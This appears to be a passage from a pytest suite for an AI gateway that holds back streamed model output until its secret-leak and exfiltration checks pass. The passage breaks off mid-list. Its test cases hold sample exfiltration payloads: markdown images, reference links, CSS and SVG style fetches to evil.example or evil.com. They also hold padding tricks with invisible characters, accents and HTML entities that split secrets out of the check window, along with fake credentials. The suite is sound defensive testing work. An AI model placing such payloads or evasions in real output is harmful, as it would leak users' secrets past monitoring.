"""Holdback streaming: text released once checked and behind; tool calls only at the end."""

from __future__ import annotations

import asyncio
import json
import time

import pytest

from agentsec.gateway import ConfigError, Gateway, UpstreamError
from agentsec.gateway.holdback import Holdback, _value_first, unclosed
from agentsec.middleware.audit import MemorySink
from agentsec.middleware.dlp import DEFAULT_DLP
from agentsec.middleware.redact import find_sensitive, fold
from agentsec.middleware.validators import ExfilLinkValidator, OutputGuard, ProtectedStringValidator
from tests.test_gateway import USER, FakeUpstream, call, chat, write_config
from tests.timing import cpu_budget

HOLDBACK = "output:\n  stream_mode: holdback\n  holdback_chars: 256\n"
SECRET = "AKIA" + "ABCDEFGHIJKLMNOP"


class FakeStream:
    def __init__(self, pieces=(), tool_calls=(), finish="stop", usage=None, fail_at=None):
        self.pieces, self.tool_calls, self.finish, self.usage = pieces, tool_calls, finish, usage
        self.fail_at = fail_at
        self.requests, self.closed = [], False

    def __call__(self, upstream, body, timeout, max_bytes):
        self.requests.append(json.loads(body))
        return self._events()

    def _events(self):
        try:
            for i, piece in enumerate(self.pieces):
                if i == self.fail_at:
                    raise UpstreamError("connection reset")
                yield {
                    "choices": [{"index": 0, "delta": {"content": piece}, "finish_reason": None}]
                }
            for tc in self.tool_calls:
                yield {"choices": [{"index": 0, "delta": {"tool_calls": [tc]}}]}
            yield {"choices": [{"index": 0, "delta": {}, "finish_reason": self.finish}]}
            if self.usage:
                yield {"choices": [], "usage": self.usage}
        finally:
            self.closed = True


def app_for(tmp_path, stream, extra=HOLDBACK, mode="enforce"):
    sink = MemorySink()
    cfg = write_config(tmp_path, extra, mode=mode)
    return Gateway(
        cfg,
        transport=FakeUpstream(),
        stream_transport=stream,
        sink=sink,
        allow_unprotected_header_identity=True,
    ), sink


def sse(text):
    frames = [f[len("data: ") :] for f in text.split("\n\n") if f.startswith("data: ")]
    done = bool(frames) and frames[-1] == "[DONE]"
    return [json.loads(f) for f in frames if f != "[DONE]"], done


def content(events):
    return "".join(
        e["choices"][0]["delta"].get("content") or "" for e in events if e.get("choices")
    )


def words(n):
    return [f"streamed word{i} " for i in range(n)]


# ------------------------------------------------------------------------ the buffer


def test_text_is_released_only_once_it_is_behind_the_head():
    held = Holdback(OutputGuard.default(), 32)
    out = []
    for piece in words(30):
        out.append(held.feed(piece))
        assert len(held.text) - len(held.released) >= min(32, len(held.text))  # behind the head
    assert out[0] == ""
    assert sum(1 for o in out if o) > 5  # released in steps, not all at the end
    assert held.text == "".join(words(30))
    assert held.text.startswith(held.released)


def test_a_secret_split_across_chunks_is_never_released():
    held = Holdback(OutputGuard.default(), 32)
    pieces = ["intro " * 8, SECRET[:6], SECRET[6:], " and more text" * 8]
    released = "".join(held.feed(p) for p in pieces)
    assert SECRET[:4] not in released
    assert held.buffering


@pytest.mark.parametrize(
    ("text", "cut"),
    [
        ("see ![a](http://x.example/?q=", 4),
        ("see [a](http://x", 4),
        ("ok [1] and <b", 11),
        ("a ```\ncode", 2),
        ("a ```x``` b", 11),
        ("done [a](b) ok", 14),
        ("tail [", 5),
    ],
)
def test_unclosed_constructs_hold_everything_after_them(text, cut):
    assert unclosed(text, fence_open=False) == cut


def test_a_fence_opened_in_released_text_holds_until_closed():
    assert unclosed("more code", fence_open=True) == 0
    assert unclosed("end```after", fence_open=True) == len("end```after")


def test_the_held_text_is_bounded():
    held = Holdback(OutputGuard.default(), 32)
    held.feed("[" + "x" * 300)  # an unclosed link that never closes
    assert held.buffering
    held.feed("y" * 10)
    assert held.text.endswith("y" * 10)


# --------------------------------------------------------------------- the gateway


def test_holdback_streams_checked_text_before_the_answer_ends(tmp_path):
    stream = FakeStream(pieces=words(40), usage={"prompt_tokens": 1, "completion_tokens": 40})
    app, sink = app_for(tmp_path, stream)
    status, text = call(app, body=chat(stream=True, stream_options={"include_usage": True}))
    events, done = sse(text)
    assert status == 200 and done
    assert content(events) == "".join(words(40))
    assert len([e for e in events if e.get("choices")]) > 5
    assert events[0]["choices"][0]["delta"]["role"] == "assistant"
    assert events[-1]["usage"]["completion_tokens"] == 40
    assert stream.requests[0]["stream"] is True
    assert stream.requests[0]["stream_options"] == {"include_usage": True}
    start = next(r for r in sink.records if r["event"] == "gateway_start")
    assert start["data"]["holdback_groups"] == ["*"]
    response = next(r for r in sink.records if r["event"] == "gateway_response")
    assert response["data"]["released_early"] > 0


def test_a_streamed_secret_is_redacted_and_never_sent(tmp_path):
    pieces = ["here it is: ", SECRET[:8], SECRET[8:], " done" * 20]
    app, _ = app_for(tmp_path, FakeStream(pieces=pieces))
    status, text = call(app, body=chat(stream=True))
    events, done = sse(text)
    assert status == 200 and done
    assert SECRET not in text and SECRET[:8] not in text
    assert "here it is" in content(events)


class BlindHoldback(Holdback):
    """A window check that sees nothing, standing in for a match the window cannot hold (a
    credential with far-away context): only the final check finds it."""

    def __init__(self, guard: OutputGuard, hold: int) -> None:
        super().__init__(OutputGuard([]), hold)


@pytest.fixture
def blind_window(monkeypatch):
    monkeypatch.setattr("agentsec.gateway.app.streaming.Holdback", BlindHoldback)


def test_a_violation_found_after_release_ends_the_stream_without_done(tmp_path, blind_window):
    protected = "P" * 200
    extra = HOLDBACK + f"  protected: [{protected}]\n"
    pieces = ["intro " * 60] + [protected[i : i + 4] for i in range(0, 200, 4)] + [" tail"]
    app, sink = app_for(tmp_path, FakeStream(pieces=pieces), extra=extra)
    status, text = call(app, body=chat(stream=True))
    events, done = sse(text)
    assert status == 200 and not done
    assert events[-1]["error"]["code"] == "output_violation"
    record = next(
        r for r in sink.records if r["event"] == "gateway_output_violation_after_delivery"
    )
    assert record["data"]["severity"] == "high"


def test_streamed_tool_calls_are_assembled_and_checked_at_the_end(tmp_path):
    calls = [
        {"index": 0, "id": "up1", "function": {"name": "search", "arguments": '{"q": "ca'}},
        {"index": 0, "function": {"arguments": 'ts"}'}},
        {"index": 1, "id": "up2", "function": {"name": "delete_repo", "arguments": "{}"}},
    ]
    app, sink = app_for(tmp_path, FakeStream(pieces=["Looking."], tool_calls=calls))
    status, text = call(app, body=chat(stream=True))
    events, done = sse(text)
    assert status == 200 and done
    sent = [tc for e in events for tc in e["choices"][0]["delta"].get("tool_calls", [])]
    assert [tc["function"]["name"] for tc in sent] == ["search"]
    assert json.loads(sent[0]["function"]["arguments"]) == {"q": "cats"}
    assert sent[0]["id"].startswith("call_") and sent[0]["id"] != "up1"
    assert events[-1]["choices"][0]["finish_reason"] == "tool_calls"
    assert any(r["event"] == "gateway_tool_calls_withheld" for r in sink.records)


def test_an_upstream_failure_before_release_is_a_plain_http_error(tmp_path):
    app, _ = app_for(tmp_path, FakeStream(pieces=words(5), fail_at=2))
    status, payload = call(app, body=chat(stream=True))
    assert status == 502 and payload["error"]["code"] == "upstream_error"


def test_an_upstream_failure_after_release_ends_with_an_error_event(tmp_path):
    stream = FakeStream(pieces=words(40), fail_at=30)
    app, sink = app_for(tmp_path, stream)
    status, text = call(app, body=chat(stream=True))
    events, done = sse(text)
    assert status == 200 and not done and content(events)
    assert events[-1]["error"]["code"] == "upstream_error"
    assert stream.closed
    assert any(r["event"] == "gateway_upstream_error" for r in sink.records)


@pytest.mark.parametrize(
    "bad",
    [{"index": 99, "function": {"name": "x"}}, {"index": True}, "not a call"],
)
def test_malformed_streamed_tool_calls_are_upstream_errors(tmp_path, bad):
    app, _ = app_for(tmp_path, FakeStream(tool_calls=[bad]))
    assert call(app, body=chat(stream=True))[0] == 502


def test_a_client_disconnect_stops_the_upstream(tmp_path):
    stream = FakeStream(pieces=words(80))
    app, sink = app_for(tmp_path, stream)
    scope = {"type": "http", "method": "POST", "path": "/v1/chat/completions"}
    scope |= {"headers": USER, "client": ("127.0.0.1", 1)}
    body = json.dumps(chat(stream=True)).encode()
    sent = []

    async def receive():
        return {"type": "http.request", "body": body, "more_body": False}

    async def send(message):
        if message["type"] == "http.response.body" and sent:
            raise OSError("client went away")
        sent.append(message)

    asyncio.run(app(scope, receive, send))
    assert stream.closed
    assert any(r["event"] == "gateway_client_disconnected" for r in sink.records)


def test_a_client_that_stops_reading_releases_the_upstream_slot(tmp_path):
    # uvicorn's send waits on a full socket buffer with no timeout: a client that never reads
    # must not hold one of the gateway-wide upstream slots (and its own) for good.
    stream = FakeStream(pieces=words(80))
    app, sink = app_for(tmp_path, stream, HOLDBACK + "limits:\n  upstream_timeout_s: 0.2\n")
    scope = {"type": "http", "method": "POST", "path": "/v1/chat/completions"}
    scope |= {"headers": USER, "client": ("127.0.0.1", 1)}
    body = json.dumps(chat(stream=True)).encode()
    sent = []

    async def receive():
        return {"type": "http.request", "body": body, "more_body": False}

    async def send(message):
        if message["type"] == "http.response.body" and sent:
            await asyncio.Event().wait()  # the write buffer is full and stays full
        sent.append(message)

    async def run():
        await asyncio.wait_for(app(scope, receive, send), 5)

    asyncio.run(run())
    assert app._upstream_active == 0
    assert stream.closed
    assert any(r["event"] == "gateway_client_disconnected" for r in sink.records)


def test_monitor_mode_delivers_the_original_text(tmp_path):
    pieces = ["key: ", SECRET, " end" * 20]
    app, _ = app_for(tmp_path, FakeStream(pieces=pieces), mode="monitor")
    events, done = sse(call(app, body=chat(stream=True))[1])
    assert done and SECRET in content(events)


def test_buffer_stays_the_default(tmp_path):
    stream = FakeStream(pieces=["never used"])
    app, _ = app_for(tmp_path, stream, extra="")
    status, text = call(app, body=chat(stream=True))
    assert status == 200 and "hello" in text and not stream.requests


def test_non_streaming_requests_ignore_holdback(tmp_path):
    stream = FakeStream(pieces=["never used"])
    app, _ = app_for(tmp_path, stream)
    status, payload = call(app, body=chat())
    assert status == 200 and payload["choices"][0]["message"]["content"] == "hello"
    assert not stream.requests


@pytest.mark.parametrize(
    "extra",
    [
        "output:\n  stream_mode: passthrough\n",
        "output:\n  stream_mode: holdback\n  holdback_chars: 8\n",
        "output:\n  stream_mode: holdback\n  holdback_chars: true\n",
        "output:\n  stream_mode: [holdback]\n",
    ],
)
def test_stream_settings_are_validated(tmp_path, extra):
    with pytest.raises(ConfigError, match="stream_mode|holdback_chars"):
        write_config(tmp_path, extra)


# ------------------------------------------------------------------- the transport


@pytest.fixture
def sse_server():
    import http.server
    import threading

    replies = {}

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_POST(self):  # noqa: N802 - http.server API
            self.rfile.read(int(self.headers["Content-Length"]))
            status, body = replies["next"]
            self.send_response(status)
            self.send_header("Content-Type", "text/event-stream")
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield replies, f"http://127.0.0.1:{server.server_address[1]}/v1"
    server.shutdown()


def _upstream(url):
    from agentsec.gateway.config import Upstream

    return Upstream(name="local", url=url, model="m")


def test_stream_transport_parses_sse(sse_server):
    from agentsec.gateway.app import http_stream_transport

    replies, url = sse_server
    replies["next"] = (
        200,
        b': keep-alive\n\nevent: x\ndata: {"a": 1}\n\ndata: {"a": 2}\r\n\r\ndata: [DONE]\n\n'
        b'data: {"after": "done"}\n\n',
    )
    assert list(http_stream_transport(_upstream(url), b"{}", 5, 10_000)) == [{"a": 1}, {"a": 2}]


@pytest.mark.parametrize(
    ("status", "body", "limit", "error"),
    [
        (200, b"data: not json\n\n", 10_000, "not JSON"),
        (200, b'data: {"a": "' + b"x" * 500 + b'"}\n\n', 100, "too large"),
        (500, b"", 10_000, "HTTP 500"),
    ],
)
def test_stream_transport_fails_closed(sse_server, status, body, limit, error):
    from agentsec.gateway.app import http_stream_transport

    replies, url = sse_server
    replies["next"] = (status, body)
    with pytest.raises(UpstreamError, match=error):
        list(http_stream_transport(_upstream(url), b"{}", 5, limit))


def test_stream_transport_unreachable():
    from agentsec.gateway.app import http_stream_transport

    # Windows retries a refused SYN for about 2 s before reporting it; a shorter deadline
    # would turn the refusal into a (correctly reported) connect timeout.
    with pytest.raises(UpstreamError, match="unreachable"):
        list(http_stream_transport(_upstream("http://127.0.0.1:1/v1"), b"{}", 10, 1000))


# ------------------------------------------------------- review regressions (Codex)


def chunks(text, size=4):
    return [text[i : i + size] for i in range(0, len(text), size)]


def released_by(guard, text, hold=32):
    held = Holdback(guard, hold)
    return "".join(held.feed(p) for p in chunks(text))


def test_a_quoted_angle_bracket_does_not_close_a_tag():
    text = '<img title=">' + "x" * 100 + '" src="//evil.example/x">' + " " * 100
    assert "evil.example" not in released_by(OutputGuard.default(), text)
    assert unclosed('<a title="x>y" href=z', fence_open=False) == 0


def test_a_window_never_reads_a_fence_as_code():
    # Released text ends inside the first block, so the next window starts there and its
    # closer reads as an opener: the image after it would look like code.
    held = Holdback(OutputGuard.default(), 256)
    # (A blank line ends the paragraph: until then the closer may still open a code span.)
    first = held.feed("```\n" + "code\n" * 240 + "```\n\n")
    assert first and held._fence_open
    released = held.feed("<img src=//evil.example/x>\n```\n" + " end" * 100)
    assert "evil.example" not in released


@pytest.mark.parametrize(
    "text",
    [
        "![a]\n\n" + "x " * 80 + "\n\n[a]: //evil.example/x\n" + " " * 100,
        "[a]: //evil.example/x\n\n" + "x " * 80 + "\n\n![a]\n" + " " * 100,
        "![a][b]\n\n" + "x " * 80 + "\n\n[b]: //evil.example/x\n" + " " * 100,
    ],
)
def test_a_reference_image_is_held_to_the_final_check(text):
    released = released_by(OutputGuard.default(), text)
    assert "![" not in released


@pytest.mark.parametrize(
    "css",
    [
        # Escaped newlines are dropped inside a CSS string: they pad "url(" out of the window.
        'url("h' + "\\\n" * 1500 + 'ttps://evil.example/c?d=X")',
        'url("h\\\fttps://evil.example/c?d=X")',  # form feed: a newline to CSS
        "image-set(/*" + "x" * 1500 + '*/"//evil.example/c?d=X" 1x)',
    ],
)
def test_a_css_fetch_cannot_be_padded_out_of_the_window(css):
    guard = OutputGuard.default()
    text = "Here it is. <style>body{background:" + css + "}</style>" + " end" * 400
    held = Holdback(guard, 256)
    released = "".join(held.feed(text[i : i + 7]) for i in range(0, len(text), 7))
    assert "evil.example" not in released
    assert held.buffering
    assert not guard.process(text).allowed or guard.process(text).violations  # final check


@pytest.mark.parametrize(
    "css",
    [
        # Foreign-content <style> text is HTML-decoded: leading zeros pad the fetch opener.
        "background:&#" + "0" * 1500 + "117;rl(//evil.example/c?d=X)",
        "background:&#x" + "0" * 1500 + "75;rl(//evil.example/c?d=X)",
        "&#" + "0" * 1500 + "64;import '//evil.example/c?d=X';",
    ],
)
def test_an_svg_style_opener_cannot_be_padded_with_a_character_reference(css):
    guard = OutputGuard.default()
    text = "<svg><style>*{" + css + "}</style></svg>" + " end" * 400
    held = Holdback(guard, 256)
    released = "".join(held.feed(text[i : i + 7]) for i in range(0, len(text), 7))
    assert "evil.example" not in released
    assert held.buffering


def test_whitespace_cannot_split_a_protected_string_out_of_the_window():
    guard = OutputGuard.default(protected=("AB",))
    # Spaces do not count toward the window, so "A" is still held when "B" arrives.
    assert released_by(guard, "A" + " " * 100 + "B" + " " * 100) == ""
    released = released_by(guard, "A" + " " * 100 + "B" + " x" * 100)
    assert "A" not in released
    # Nor do invisible characters between the spaces.
    assert "A" not in released_by(guard, "A" + " \u200b" * 100 + "B" + " x" * 100)


@pytest.mark.parametrize("pad", ["\u200b", "\u2060", "\ufe0f", "\U000e0041"])
@pytest.mark.parametrize(
    "guard, first, second",
    [
        (OutputGuard([ProtectedStringValidator(["CANARY-7f3a9b2c"])]), "CANARY-7f", "3a9b2c"),
        (OutputGuard.default(), "ghp_Zk3Q9vLm", "Xp2Rt8Wn4Yb6Hc1Jd5Kf7Gs0Mq3Lr"),
    ],
)
def test_invisible_characters_cannot_split_a_value_out_of_the_window(guard, first, second, pad):
    # Validators read text folded (invisible characters dropped), so the window counts it so too.
    text = "hello " + first + pad * 2000 + second + " and more text" * 60
    assert guard.process(text).violations or guard.process(text).text != text
    held = Holdback(guard, 256)
    released = fold("".join(held.feed(p) for p in chunks(text, 7)))
    assert first + second not in released


@pytest.mark.parametrize("pad", ["´" * 900, "‾" * 900, "¨" * 900, " " + "́" * 900, "˝" * 900])
def test_accents_on_a_space_cannot_split_a_protected_string_out_of_the_window(pad):
    # The protected-string check drops a space and the marks on it, and "´" folds to a
    # space plus U+0301: none of it counts toward the window.
    secret = "internal-db7.corp.example"
    guard = OutputGuard.default(protected=[secret])
    text = "internal-db7" + pad + ".corp.example" + " and more text" * 60
    assert not guard.process(text).allowed
    held = Holdback(guard, 256)
    released = "".join(held.feed(p) for p in chunks(text, 16))
    assert ".corp.example" not in released and held.buffering


def test_accent_padding_through_the_gateway_is_not_delivered(tmp_path):
    secret = "internal-db7.corp.example"
    extra = f"output:\n  stream_mode: holdback\n  holdback_chars: 256\n  protected: [{secret}]\n"
    text = "internal-db7" + "´" * 900 + ".corp.example" + " and more text" * 60
    app, sink = app_for(tmp_path, FakeStream(pieces=chunks(text, 16)), extra=extra)
    status, body = call(app, body=chat(stream=True))
    assert ".corp.example" not in content(sse(body)[0])
    assert not any(r["event"] == "gateway_output_violation_after_delivery" for r in sink.records)


def test_marks_after_a_letter_still_count_toward_the_window():
    held = Holdback(OutputGuard.default(protected=["CANARY-7f3a9b2c"]), 32)
    text = "café and résumé words, then more words " * 6
    assert "café" in "".join(held.feed(p) for p in chunks(text)) and not held.buffering


@pytest.mark.parametrize(
    "pad",
    ["&#8203;" * 200, "&ZeroWidthSpace;" * 50, "&#x200b;&#32;" * 200, "&shy" * 300]
    + ["&acute;" * 200, "&oline;" * 200],
)
def test_character_references_cannot_split_a_value_out_of_the_window(pad):
    # A client shows each as nothing or a space, but here each counts as several characters.
    guard = OutputGuard([ProtectedStringValidator(["CANARY-7f3a9b2c"])])
    text = "hello CANARY-7f" + pad + "3a9b2c" + " and more text" * 60
    held = Holdback(guard, 256)
    released = "".join(held.feed(p) for p in chunks(text, 7))
    assert "3a9b2c" not in released and held.buffering


@pytest.mark.parametrize("ref", ["&#180;", "&#769;", "&#x301;"])
def test_whole_character_references_cannot_split_a_value_out_of_the_window(ref):
    # Fed one whole reference per piece, so no partial reference sits at the end of the pending
    # text (a partial decodes to nothing and is held anyway, which would hide a regression).
    guard = OutputGuard([ProtectedStringValidator(["CANARY-7f3a9b2c"])])
    pieces = ["hello CANARY-7f "] + [ref] * 200 + ["3a9b2c"] + [" and more text"] * 60
    held = Holdback(guard, 256)
    released = "".join(held.feed(p) for p in pieces)
    assert "3a9b2c" not in released and held.buffering


@pytest.mark.parametrize("zeros", [300, 5000])
def test_a_reference_padded_with_zeros_cannot_split_a_value(zeros):
    # "&#000...51;" is "3": one character on screen, any number here.
    guard = OutputGuard([ProtectedStringValidator(["CANARY-7f3a9b2c"])])
    text = "hello CANARY-7f&#" + "0" * zeros + "51;a9b2c" + " and more text" * 60
    held = Holdback(guard, 256)
    released = "".join(held.feed(p) for p in chunks(text, 7))
    assert "a9b2c" not in released and held.buffering
    assert not guard.process(text).allowed


def test_references_that_show_as_text_are_released():
    held = Holdback(OutputGuard([ProtectedStringValidator(["CANARY-7f3a9b2c"])]), 32)
    text = "the query a=1&b=2&amp;c=3 &lt;b&gt; &#65; for the docs, then more words " * 3
    assert "a=1&b=2" in "".join(held.feed(p) for p in chunks(text)) and not held.buffering


@pytest.mark.parametrize("pad", ["\u200b", " "])
@pytest.mark.parametrize("head", ["x", "[x"])
def test_padding_streamed_a_character_at_a_time_is_not_rescanned(pad, head):
    # Padding does not count toward the window, so each chunk of it used to rescan the whole
    # pending text: quadratic CPU (minutes at the largest window) that the model can be steered
    # into.
    held = Holdback(OutputGuard.default(), 4096)
    with cpu_budget(2.0):
        for ch in head + "y" * 4097 + pad * (7 * 4096 - 10):
            held.feed(ch)
    assert not held.buffering


@pytest.mark.parametrize("eol", ["\n", "\r", "\r\n"])
@pytest.mark.parametrize("size", [1, 4, 7])
def test_a_reference_definition_after_a_released_line_break_is_checked(size, eol):
    # A long unclosed label holds its "[" and releases the line end before it: the window must
    # still see the definition at a line start, as the final check does. A lone "\r" ends a line.
    label = "L" * 300
    text = (
        f"See [the source][{label}] for more.{eol}[{label}]: //evil.example/c?d=X{eol}" + " x" * 400
    )
    for guard in (OutputGuard.default(), OutputGuard([ExfilLinkValidator(["ok.example"])])):
        assert guard.process(text).violations  # the final check flags it
        held = Holdback(guard, 256)
        assert "evil.example" not in "".join(held.feed(p) for p in chunks(text, size))


def test_a_stream_cut_before_done_is_an_upstream_error(sse_server):
    from agentsec.gateway.app import http_stream_transport

    replies, url = sse_server
    replies["next"] = (200, b'data: {"choices":[{"delta":{"content":"partial"}}]}\n\n')
    with pytest.raises(UpstreamError, match=r"without \[DONE\]"):
        list(http_stream_transport(_upstream(url), b"{}", 5, 10_000))


@pytest.mark.parametrize(
    "body",
    [
        b'data: {"a": 1}\r\rdata: [DONE]\r\r',
        b'data: {"a":\ndata: 1}\n\ndata: [DONE]\n\n',
        b'data:{"a": 1}\r\n\r\ndata:[DONE]\r\n\r\n',
    ],
)
def test_stream_transport_handles_sse_line_endings_and_multiline_data(sse_server, body):
    from agentsec.gateway.app import http_stream_transport

    replies, url = sse_server
    replies["next"] = (200, body)
    assert list(http_stream_transport(_upstream(url), b"{}", 5, 10_000)) == [{"a": 1}]


class _Reads:
    """An upstream response that hands out ``chunks`` one read at a time, on a CPU budget."""

    status = 200

    def __init__(self, chunks, cpu_s=5.0):
        self.chunks, self.end = iter(chunks), time.thread_time() + cpu_s

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        pass

    def read1(self, _size):
        assert time.thread_time() < self.end, "the parser re-reads the unfinished line"
        return next(self.chunks, b"")


def _parse(monkeypatch, body, size):
    from agentsec.gateway.app import http_stream_transport, upstream

    reads = _Reads(body[i : i + size] for i in range(0, len(body), size))
    monkeypatch.setattr(upstream, "_open", lambda *a: reads)
    return list(http_stream_transport(_upstream("http://127.0.0.1:1/v1"), b"{}", 60, 5_000_000))


def test_a_long_sse_line_in_small_chunks_is_not_rescanned(monkeypatch):
    body = b'data: {"a": "' + b"x" * 2_000_000 + b'"}\r\n\r\ndata: [DONE]\n\n'
    events = _parse(monkeypatch, body, 64)  # took about 40 s of CPU; now a fraction of one
    assert [len(e["a"]) for e in events] == [2_000_000]


@pytest.mark.parametrize("size", [1, 2, 3, 7, 1000])
def test_sse_line_ends_split_across_reads_give_the_same_events(monkeypatch, size):
    body = (
        b'data: {"a":\r\ndata: 1}\r\n\r\n: note\rdata: {"a": 2}\r\rdata: {"a": 3}\n\r\n'
        b"data: [DONE]\r\r"  # the last CR ends its line only when the stream ends
    )
    assert _parse(monkeypatch, body, size) == [{"a": 1}, {"a": 2}, {"a": 3}]


def test_a_stream_exactly_at_the_size_cap_is_accepted(sse_server):
    from agentsec.gateway.app import http_stream_transport

    replies, url = sse_server
    body = b'data: {"a": 1}\r\rdata: [DONE]\r\r'
    replies["next"] = (200, body)
    assert list(http_stream_transport(_upstream(url), b"{}", 5, len(body))) == [{"a": 1}]


# A destination holds balanced parentheses (cmark, markdown-it, _MD_DEST), and an image inside
# alt text is still an image: the "(" after "]" is closed only by its own ")". Holding less
# releases "https://ok.com:(a)" first, and its host is switched to evil.com later by userinfo.
@pytest.mark.parametrize(
    "opener",
    [
        "![a](https://ok.com:(a)",  # balanced parens inside the destination
        "![a](https://ok.com:\\)",  # an escaped ")" does not close it
        "![![b](x)](https://ok.com:",  # the outer image of a nested one
        "[![b](x)](https://ok.com:",  # a link around an image
    ],
)
def test_a_destination_is_held_until_its_own_closing_paren(opener):
    held = Holdback(OutputGuard([ExfilLinkValidator(["ok.com"])]), 256)
    pieces = ["Here: " + opener, *["B" * 50] * 20, "@evil.com/c2VjcmV0>)", *[" x" * 50] * 8]
    out = "".join(held.feed(p) for p in pieces)
    assert "evil.com" not in out
    assert held.buffering


@pytest.mark.parametrize(
    ("text", "cut"),
    [
        ("see ![a](u(v)w) then", len("see ![a](u(v)w) then")),
        ("see ![a](u(v)w", 4),
        ("see ![a](<u)> then", 4),
        ("see ![a](<u)>) then", len("see ![a](<u)>) then")),
        ("see ![a](u\\)", 4),
        ("x ![![b](c)](d) y", len("x ![![b](c)](d) y")),
        ("x ![![b](c)](d", 2),
        ("x ![![b](c)", 2),
        ("x [a\\](b(c) y", 2),
        # cmark finds no destination in "(not a link)": a reference image, held as one.
        ("see ![r](not a link) then", 4),
        ("see ![r](<a\nb>) then", 4),
        ("x [a](b c ![r] d) y", 10),
        ('see ![r](u "t") then', len('see ![r](u "t") then')),
        # U+00A0 does not start a pointy destination: "<a" is a bare one, closed at ")".
        ('x ![x](\xa0<a)> "![r]") y', 14),
        # A plain "[" with a "]" after it is released, as before (a stray one in code).
        ("x [a [b](c) y", len("x [a [b](c) y")),
        ('```\nprint("[")\n```\nthen [x] text and more', 41),
    ],
)
def test_unclosed_matches_brackets_and_parens_as_cmark_does(text, cut):
    assert unclosed(text, fence_open=False) == cut


@pytest.mark.parametrize("definition", ["[r]: https://ok.com:(a)", "[r]: https://ok.com:"])
def test_an_image_with_no_valid_destination_is_held_as_a_reference_image(definition):
    held = Holdback(OutputGuard([ExfilLinkValidator(["ok.com"])]), 256)
    text = "Look ![r](not a link) here\n\n" + definition + "B" * 1000 + "@evil.com/c2VjcmV0\n"
    out = "".join(held.feed(text[i : i + 40]) for i in range(0, len(text), 40))
    assert "![r]" not in out and "evil.com" not in out
    # The final check reads it as cmark does: an image fetching the definition's URL.
    found = OutputGuard([ExfilLinkValidator(["ok.com"])]).process(text).violations
    assert [v.message for v in found] == ["external image URL"]


def test_a_long_space_run_in_a_link_does_not_backtrack():
    # Ambiguous whitespace made a failed link match polynomial in the space run, paid again on
    # every streamed chunk while holding the GIL (a gateway-wide stall).
    with cpu_budget(2.0):
        text = "[a](" + " " * 2000 + "x y)"
        assert unclosed(text, False) == len(text)
        held = Holdback(OutputGuard.default(), 256)
        text = "Sure. [a](" + " " * 1500 + "x y) more words here"
        for i in range(0, len(text), 4):
            held.feed(text[i : i + 4])


@pytest.mark.parametrize("dest", ['( x "t" )', '(\n x\n "t"\n)', "(x)", "( )", "(\r\n<x y>\r\n)"])
def test_links_with_whitespace_around_the_destination_still_close(dest):
    assert unclosed(f"![a]{dest} after", False) == len(f"![a]{dest} after")


# A value-first name/value pair is redacted only once its name arrives, past the window.
_PAD = "".join(f', "a{i}": "ordinary description text number {i}"' for i in range(8))
_YPAD = "".join(f"  a{i}: ordinary description text number {i}\n" for i in range(8))
_UPAD = "".join(f" a{i}=ordinary_description_text_number_{i}" for i in range(8))
_APAD = "".join(f' a{i}="ordinary description text number {i}"' for i in range(8))


@pytest.mark.parametrize(
    "text",
    [
        '{"value": "PW"' + _PAD + ', "name": "DB_PASSWORD"}',
        '{\\"Parameter_Value\\": \\"PW\\"' + _PAD + ', \\"name\\": \\"DB_PASSWORD\\"}',
        "- value: PW\n" + _YPAD + "  name: DB_PASSWORD\n",
        "item { value = PW" + _UPAD + " name = DB_PASSWORD }",
        "ParameterValue=PW," + _UPAD + ",ParameterKey=DB_PASSWORD",
        # The key as the detectors read it: folded, or HTML-decoded.
        '{"va\u200blue": "PW"' + _PAD + ', "name": "DB_PASSWORD"}',
        '{"val\u00adue": "PW"' + _PAD + ', "name": "DB_PASSWORD"}',
        '{"\uff56\uff41\uff4c\uff55\uff45": "PW"' + _PAD + ', "name": "DB_PASSWORD"}',
        '{\uff02value\uff02\uff1a "PW"' + _PAD + ', "name": "DB_PASSWORD"}',
        '{"value"\u200b: "PW"' + _PAD + ', "name": "DB_PASSWORD"}',
        '{"&#118;alue": "PW"' + _PAD + ', "name": "DB_PASSWORD"}',
        '{"&#x76;alue": "PW"' + _PAD + ', "name": "DB_PASSWORD"}',
        '{"%76alue": "PW"' + _PAD + ', "name": "DB_PASSWORD"}',
        ('{"value": "PW"' + _PAD + ', "name": "DB_PASSWORD"}').replace('"', "&quot;"),
        # An attribute a name can still follow inside its tag.
        '<input value="PW"' + _APAD + ' name="db_password" id="q">',
    ],
)
def test_a_value_first_secret_is_never_released_before_its_name(text):
    secret = "Zq7v" + "R2pLm9" + "xKt4Wb"
    text = "Here is the entry:\n" + text.replace("PW", secret) + "\nDone." + " more" * 100
    found = find_sensitive(text, escapes=True)
    assert any(secret in text[f.start : f.end] for f in found)  # redacted at the end
    held = Holdback(OutputGuard.default(dlp=DEFAULT_DLP), 32)
    out = "".join(held.feed(p) for p in chunks(text, 8))
    assert secret not in out and held.buffering


@pytest.mark.parametrize(
    "text",
    [
        "The value of x is 3, and its value matters. ",
        '<input name="items" value="a"> <input value=\'b\' type="text" /> ',
        "<property><value>3</value><name>x</name></property> ",
    ],
)
def test_prose_about_a_value_still_streams(text):
    text += "".join(words(200))
    held = Holdback(OutputGuard.default(dlp=DEFAULT_DLP), 32)
    out = "".join(held.feed(p) for p in chunks(text, 8))
    assert not held.buffering and out.startswith(text[:20])


def test_the_value_key_check_is_linear():
    with cpu_budget(2.0):
        for text, found in (
            ("value" + " " * 200_000, False),
            ("value\\" * 40_000, False),
            ("-value" * 40_000, False),
            ('<x value="a">' * 20_000, False),
            ('&<x value="a" b="c">' * 10_000, False),
            ('<x value="a" b="c"' * 10_000, True),
            ('value="' + "a" * 200_000, True),
            ("\uff56alue\u200b" * 30_000, False),
        ):
            assert _value_first(text) is found


_PW = "Tr0ub4dor" + "-x9Lq"
_COL = "pass" + "word"


@pytest.mark.parametrize(
    ("header", "row", "last"),
    [
        ([f"user,{_COL}"], "user{:03d}, ", f"admin,{_PW}"),
        ([f"user\t{_COL}"], "user{:03d}\t ", f"admin\t{_PW}"),
        ([f"| user | {_COL} |", "|---|---|"], "| user{:03d} |   |", f"| admin | {_PW} |"),
        ([f"user,{_COL[:4]}\u200b{_COL[4:]}"], "user{:03d}, ", f"admin,{_PW}"),
